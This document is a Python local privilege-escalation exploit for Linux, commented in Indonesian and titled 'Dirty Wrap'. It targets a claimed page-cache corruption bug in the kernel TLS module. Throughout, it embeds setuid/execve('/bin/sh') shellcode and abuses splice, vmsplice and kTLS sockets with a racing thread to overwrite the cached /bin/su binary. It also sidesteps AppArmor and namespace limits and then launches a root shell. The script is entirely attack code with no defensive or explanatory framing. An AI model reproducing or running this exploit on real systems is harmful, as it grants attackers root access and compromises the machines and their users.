#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
Dirty Wrap - page cache corruption bug di modul tls Linux (CVE-2026-xxxxx)
Kompatibel Python 2.7 dan Python 3.x.
"""

from __future__ import print_function

import os
import sys
import socket
import ctypes
import threading

# --- konstanta Linux ---
SOL_TCP       = 6
TCP_ULP       = 31
SOL_TLS       = 282
TLS_TX        = 1
MSG_MORE      = 0x8000
MSG_DONTWAIT  = 0x40
SPLICE_F_MORE = 4

# TLS_CRYPTO_INFO: versi TLS 1.2 + AES-GCM-128, kunci nol
TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(bytearray(37))

# shellcode x86-64: setuid(0) + execve("/bin/sh")
PAYLOAD_HEX = (
    "31ff"
    "6a6958"
    "0f05"
    "31d2"
    "52"
    "48b82f62696e2f736800"
    "50"
    "4889e7"
    "52"
    "57"
    "4889e6"
    "6a3b58"
    "0f05"
)

# Python 2: bytes.fromhex tidak ada -> pakai binascii.unhexlify
if hasattr(bytes, "fromhex"):
    PAYLOAD = bytes.fromhex(PAYLOAD_HEX)
else:
    import binascii
    PAYLOAD = binascii.unhexlify(PAYLOAD_HEX)

TARGET = "/bin/su"

# switch interval GIL (Python 2.7 dan 3.x sama)
try:
    sys.setswitchinterval(1e-6)
except AttributeError:
    sys.setcheckinterval(1)

libc = ctypes.CDLL(None)
splice = libc.splice
vmsplice = libc.vmsplice

target = os.open(TARGET, os.O_RDONLY)
entry_off = int.from_bytes(os.pread(target, 8, 24), "little") if hasattr(int, "from_bytes") else \
    int(binascii.hexlify(os.pread(target, 8, 24)), 16)

sock = socket.socket()
sock.bind(("", 0))
sock.connect(sock.getsockname())
sock_fd = sock.fileno()

unshare_bond = "unshare -Urn ip l a x type bond 2>/dev/null"
os.system("aa-exec -p rpm " + unshare_bond + " || " + unshare_bond)

sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)

pipe_r, pipe_w = os.pipe()
sp_a, sp_b = socket.socketpair()
sp_b_fd = sp_b.fileno()

gadget_buf = ctypes.create_string_buffer(4096)
gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

step = [0]
payload_box = [b"\x90"]


def race_sender():
    while True:
        if step[0] == 1:
            sock.send(payload_box[0][:1], MSG_MORE)
            step[0] = 2
        elif step[0] == 3:
            sock.send(payload_box[0], MSG_MORE)
            step[0] = 4


threading.Thread(target=race_sender, daemon=True).start()


def first_wrong_byte():
    cur = os.pread(target, len(PAYLOAD), entry_off)
    for i in range(len(PAYLOAD)):
        # Python 2: cur[i] adalah str char; Python 3: int
        c = cur[i]
        if not isinstance(c, int):
            c = ord(c)
        if c != PAYLOAD[i]:
            return i
    return -1


deterministic = True
pos = first_wrong_byte()
while pos >= 0:
    n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)

    if deterministic:
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
        sp_a.send(16 * b"C")
        splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
        splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
        sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
    else:
        n = min(n, 15)
        filler = 16 - n
        payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
        step[0] = 1
        while step[0] != 2:
            pass
        sp_a.send(filler * b"C")
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
        vmsplice(pipe_w, gadget_iov, 1, 0)
        step[0] = 3
        splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
        while step[0] != 4:
            pass
        step[0] = 0

    sock.send(b"Z")
    try:
        sock.recv(1 << 20, MSG_DONTWAIT)
    except OSError:
        pass

    nxt = first_wrong_byte()
    if deterministic and nxt == pos:
        deterministic = False
    pos = nxt

os.execl(TARGET, TARGET)
